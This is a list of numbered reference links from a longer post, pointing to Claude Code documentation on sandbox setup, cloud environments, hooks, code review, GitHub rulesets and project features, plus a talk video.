- [21] install `bubblewrap` and `socat` <https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2>
- [22] docs <https://code.claude.com/docs/en/sandbox-troubleshooting>
- [23] cloud session <https://code.claude.com/docs/en/claude-code-on-the-web>
- [24] how a cloud session is isolated <https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation>
- [25] compare the options <https://code.claude.com/docs/en/sandbox-environments>
- [26] cloud environment <https://code.claude.com/docs/en/cloud-environments>
- [27] claude.ai/code <https://claude.ai/code>
- [28] what actually carries over <https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup>
- [29] default list <https://code.claude.com/docs/en/cloud-environments#default-allowed-domains>
- [30] Self-hosted environments <https://code.claude.com/docs/en/self-hosted-environments>
- [31] network secrets <https://code.claude.com/docs/en/cloud-environments#add-network-secrets>
- [32] the ones that are harder to fool <https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/>
- [33] works without any setup <https://code.claude.com/docs/en/skills#run-and-verify-your-app>
- [34] `/goal` <https://code.claude.com/docs/en/goal>
- [35] hooks <https://code.claude.com/docs/en/hooks>
- [36] compare `/goal` and a Stop hook <https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running>
- [37] write a good condition <https://code.claude.com/docs/en/goal#write-an-effective-condition>
- [38] read the log <https://code.claude.com/docs/en/hooks#debug-hooks>
- [39] more examples <https://code.claude.com/docs/en/hooks-guide>
- [40] auto-fix <https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests>
- [41] code owners <https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners>
- [42] rulesets <https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets>
- [43] environments <https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments>
- [44] On our team <https://claude.dev/blog/solving-code-review-at-anthropic/>
- [45] Code Review <https://code.claude.com/docs/en/code-review>
- [46] GitHub Action <https://code.claude.com/docs/en/github-actions>
- [47] Action <https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code>
- [48] compare the different reviewers <https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review>
- [49] `REVIEW.md` <https://code.claude.com/docs/en/code-review-customize>
- [50] Claude Ship <https://code.claude.com/docs/en/claude-ship>
- [51] join the waitlist <https://claude.com/form/projects>
- [52] what threads pick up from your repositories <https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories>
- [53] just tell it <https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project>
- [54] scheduled task <https://code.claude.com/docs/en/routines>
- [55] usage <https://code.claude.com/docs/en/claude-projects#usage-and-cost>
- [56] run a thread on your own computer <https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer>
- [57] best practices in the docs <https://code.claude.com/docs/en/best-practices>
- [58] my talk <https://youtu.be/vlfCjWuv4es>
